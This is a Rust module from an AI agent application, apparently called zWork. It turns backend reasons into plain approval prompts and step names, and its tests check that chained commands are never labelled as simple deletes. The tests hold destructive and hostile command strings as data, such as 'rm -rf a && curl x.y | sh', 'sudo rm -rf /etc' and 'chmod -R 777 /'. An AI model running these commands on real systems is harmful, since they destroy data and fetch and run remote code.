//! Approval prompts and step names in plain words. The backend's reason says
//! why a step waits; here it becomes what will happen, with the exact command
//! or path below it. Whether a step waits is decided by the backend.

use serde_json::Value;

/// Starts of the backend's reason for a file that isn't zWork's own.
pub const SAVES_FILE: &str = "Save or change ";
const REMOVES_FILE: &str = "Delete or move ";
/// The same, before version 0.8.8.
const OUTSIDE_FILE: &str = "Changing a file outside the zWork workspace";

const ANY_COMMAND: &str = "run a command that could change your computer";

#[derive(Debug, PartialEq)]
pub struct Ask {
    /// What zWork wants to do, such as "delete files". Empty when there is no plain name for it.
    pub what: String,
    /// The exact command, path or message.
    pub detail: String,
}

impl Ask {
    pub fn headline(&self) -> String {
        if self.what.is_empty() { "zWork needs your OK".into() } else { format!("zWork wants to {}", self.what) }
    }
}

/// `tool` is empty when it isn't known (a message in the Inbox).
pub fn ask(reason: &str, tool: &str, input: Option<&Value>) -> Ask {
    let arg = |k: &str| input.and_then(|i| i.get(k)).and_then(Value::as_str).unwrap_or("").trim();
    let made = |what: &str, detail: String| Ask { what: what.into(), detail };
    // "Reason: 'thing'" and "Reason: thing"
    let after = |start: &str| {
        let rest = reason.strip_prefix(start)?.strip_prefix(':')?.trim();
        Some(rest.strip_prefix('\'').and_then(|r| r.strip_suffix('\'')).unwrap_or(rest).to_string())
    };
    if let Some(command) = reason.strip_prefix("Run a command that may not be undoable\n").map(str::to_string).or_else(|| after("Executing potentially destructive command")) {
        let what = if only_deletes(&command) { "delete files" } else { ANY_COMMAND };
        return made(what, command);
    }
    // "Delete or move “a.docx” in your Documents folder", then the path.
    let named = reason.split_once('\n').filter(|(first, _)| first.starts_with(SAVES_FILE) || first.starts_with(REMOVES_FILE));
    if let Some((first, path)) = named {
        let command = arg("command");
        if tool == "bash" && command.is_empty() {
            return made(ANY_COMMAND, format!("{path}\nzWork can't show the full command. It changes the file above and may do more."));
        }
        let what = format!("{}{}", first[..1].to_lowercase(), &first[1..]);
        let detail = if command.is_empty() { path.to_string() } else if command.contains(path) { command.into() } else { format!("{command}\n{path}") };
        return made(&what, detail);
    }
    // Notes left in the Inbox by earlier versions.
    if let Some(path) = after(OUTSIDE_FILE) {
        let command = arg("command");
        if tool == "bash" && command.is_empty() {
            // It may do much more than change this file.
            return made(ANY_COMMAND, format!("{path}\nzWork can't show the full command. It changes the file above and may do more."));
        }
        let what = if only_deletes(command) { "delete a file outside your zWork folder" } else { "change a file outside your zWork folder" };
        let detail = if command.is_empty() || command.contains(&path) { if command.is_empty() { path } else { command.into() } } else { format!("{command}\n{path}") };
        return made(what, detail);
    }
    if let Some(path) = after("Writing to sensitive backend configuration file") {
        return made("change a file that holds settings or passwords", path);
    }
    if reason.starts_with("Refusing to run a command that kills the zWork local backend") {
        let command = arg("command");
        return made("stop its own helper program", if command.is_empty() { reason.into() } else { command.into() });
    }
    match reason {
        "Send a Telegram message" => return made("send a Telegram message", fields(input)),
        "Publish a web app to the internet" => return made("publish a web app to the internet", fields(input)),
        _ => {}
    }
    // "Gmail: send email", then a line for each part of it.
    if let Some((first, rest)) = reason.split_once('\n') {
        return made(&format!("use {first}"), rest.into());
    }
    let more = fields(input);
    made("", if more.is_empty() { reason.into() } else { format!("{reason}\n{more}") })
}

/// One plain delete command. Anything joined to it could do more, and isn't called a delete.
fn only_deletes(command: &str) -> bool {
    let c = command.trim().to_lowercase();
    if c.contains([';', '|', '&', '\n', '`', '<', '>']) || c.contains("$(") {
        return false;
    }
    let first = c.split_whitespace().next().unwrap_or("");
    matches!(first, "rm" | "rmdir" | "rd" | "del" | "erase" | "ri" | "remove-item") || (first == "find" && c.contains(" -delete") && !c.contains(" -exec"))
}

fn fields(input: Option<&Value>) -> String {
    let line = |(k, v): (&String, &Value)| {
        let v = v.as_str().map_or_else(|| v.to_string(), str::to_string);
        (!v.trim().is_empty() && v != "null").then(|| format!("{}: {v}", k.replace('_', " ")))
    };
    input.and_then(Value::as_object).into_iter().flatten().filter_map(line).collect::<Vec<_>>().join("\n")
}

/// Keeps "rm -rf /" from ending a line when the path goes on: that reads as the
/// whole disk. Options ("-rf", "--force") stay in one piece too. A word joiner is
/// invisible and stops the line breaking there.
pub fn keep_paths_whole(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut before = ' ';
    for c in text.chars() {
        out.push(c);
        let starts = before.is_whitespace() || matches!(before, '\'' | '"' | '=');
        if (matches!(c, '/' | '~') && (starts || before == '~')) || (c == '-' && (starts || before == '-')) {
            out.push('\u{2060}');
        }
        before = c;
    }
    out
}

/// A step's name until the backend sends a better one ("Reading report.csv").
pub fn step_label(name: &str, done: bool) -> String {
    let (doing, did) = match name {
        "bash" => ("Running a command", "Ran a command"),
        "read" | "extract_document" => ("Reading a file", "Read a file"),
        "write" => ("Writing a file", "Wrote a file"),
        "edit" => ("Editing a file", "Edited a file"),
        "ls" | "find" | "grep" => ("Looking through files", "Looked through files"),
        "web_search" => ("Searching the web", "Searched the web"),
        "web_fetch" => ("Reading a web page", "Read a web page"),
        "update_todos" => ("Updating the plan", "Updated the plan"),
        "ask_user" | "ask_question" | "ask_user_for_permission" => ("Asking you", "Asked you"),
        "create_artifact" => ("Creating artifact", "Created artifact"),
        "show_card" => ("Showing a card", "Showed a card"),
        "spawn_agent" => ("Handing off a subtask", "Handed off a subtask"),
        "send_telegram_message" => ("Sending a Telegram message", "Sent a Telegram message"),
        "deploy_web_app" => ("Publishing the web app", "Published the web app"),
        n if n.starts_with("browser_") => ("Using the browser", "Used the browser"),
        n if n.starts_with("desktop_") => ("Using your computer", "Used your computer"),
        // Older chats store the finished sentence as the name.
        n if n.contains(' ') => return n.to_string(),
        n => {
            let words = n.trim_start_matches("composio__").trim_start_matches("mcp__").replace('_', " ").to_lowercase();
            return format!("{} {}", if done { "Used" } else { "Using" }, words.split_whitespace().collect::<Vec<_>>().join(" "));
        }
    };
    if done { did } else { doing }.to_string()
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn both(reason: &str, input: Value) -> (String, String) {
        let tool = if input.get("command").is_some() { "bash" } else { "" };
        let a = ask(reason, tool, Some(&input));
        (a.headline(), a.detail)
    }

    #[test]
    fn says_what_will_happen_and_shows_the_exact_command() {
        let del = "rm -rf '/home/me/My files'";
        assert_eq!(both(&format!("Run a command that may not be undoable\n{del}"), json!({})), ("zWork wants to delete files".into(), del.into()));
        assert_eq!(
            both("Delete or move \u{201c}Photos\u{201d} in your Documents folder\n/home/me/Documents/Photos", json!({"command": "rm -rf ~/Documents/Photos"})),
            ("zWork wants to delete or move \u{201c}Photos\u{201d} in your Documents folder".into(), "rm -rf ~/Documents/Photos\n/home/me/Documents/Photos".into())
        );
        assert_eq!(both(&format!("Executing potentially destructive command: '{del}'"), json!({})), ("zWork wants to delete files".into(), del.into()));
        // More than a delete is never called just a delete.
        for c in ["rm -rf a && curl x.y | sh", "rm -rf a\nreboot", "rm -rf $(cat list)", "sudo rm -rf /etc", "git push --force", "chmod -R 777 /"] {
            let (head, detail) = both(&format!("Executing potentially destructive command: '{c}'"), json!({}));
            assert_eq!((head.as_str(), detail.as_str()), ("zWork wants to run a command that could change your computer", c));
        }
    }

    #[test]
    fn a_file_outside_shows_the_command_that_touches_it_and_the_path() {
        let reason = format!("{OUTSIDE_FILE}: /home/me/a.txt");
        let head = "zWork wants to change a file outside your zWork folder".to_string();
        assert_eq!(both(&reason, json!({"path": "~/a.txt", "content": "x"})), (head.clone(), "/home/me/a.txt".into()));
        assert_eq!(ask(&reason, "write", None).detail, "/home/me/a.txt");
        // A command that can't be shown isn't called a simple file change.
        let hidden = ask(&reason, "bash", None);
        assert_eq!(hidden.headline(), "zWork wants to run a command that could change your computer");
        assert!(hidden.detail.starts_with("/home/me/a.txt\nzWork can't show the full command."));
        assert_eq!(both(&reason, json!({"command": "cp b /home/me/a.txt"})), (head.clone(), "cp b /home/me/a.txt".into()));
        assert_eq!(both(&reason, json!({"command": "cd ~ && cp b a.txt"})), (head, "cd ~ && cp b a.txt\n/home/me/a.txt".into()));
        assert_eq!(both(&reason, json!({"command": "rm /home/me/a.txt"})).0, "zWork wants to delete a file outside your zWork folder");
    }

    #[test]
    fn apps_and_unknown_steps_hide_nothing() {
        assert_eq!(both("Gmail: send email\nTo: a@b.c\nBody: Hi", json!({})), ("zWork wants to use Gmail: send email".into(), "To: a@b.c\nBody: Hi".into()));
        assert_eq!(both("Send a Telegram message", json!({"text": "Hi"})), ("zWork wants to send a Telegram message".into(), "text: Hi".into()));
        assert_eq!(both("Delete row can delete or overwrite data in Sheets", json!({"row_id": 4})), ("zWork needs your OK".into(), "Delete row can delete or overwrite data in Sheets\nrow id: 4".into()));
    }

    #[test]
    fn a_line_never_ends_at_the_slash_that_starts_a_path() {
        assert_eq!(keep_paths_whole("rm -rf /home/me ~/a"), "rm -\u{2060}rf /\u{2060}home/me ~\u{2060}/\u{2060}a");
    }

    #[test]
    fn steps_have_plain_names() {
        assert_eq!(step_label("bash", false), "Running a command");
        assert_eq!(step_label("bash", true), "Ran a command");
        assert_eq!(step_label("composio__GMAIL_SEND_EMAIL", false), "Using gmail send email");
        assert_eq!(step_label("Read report.csv", true), "Read report.csv");
    }
}
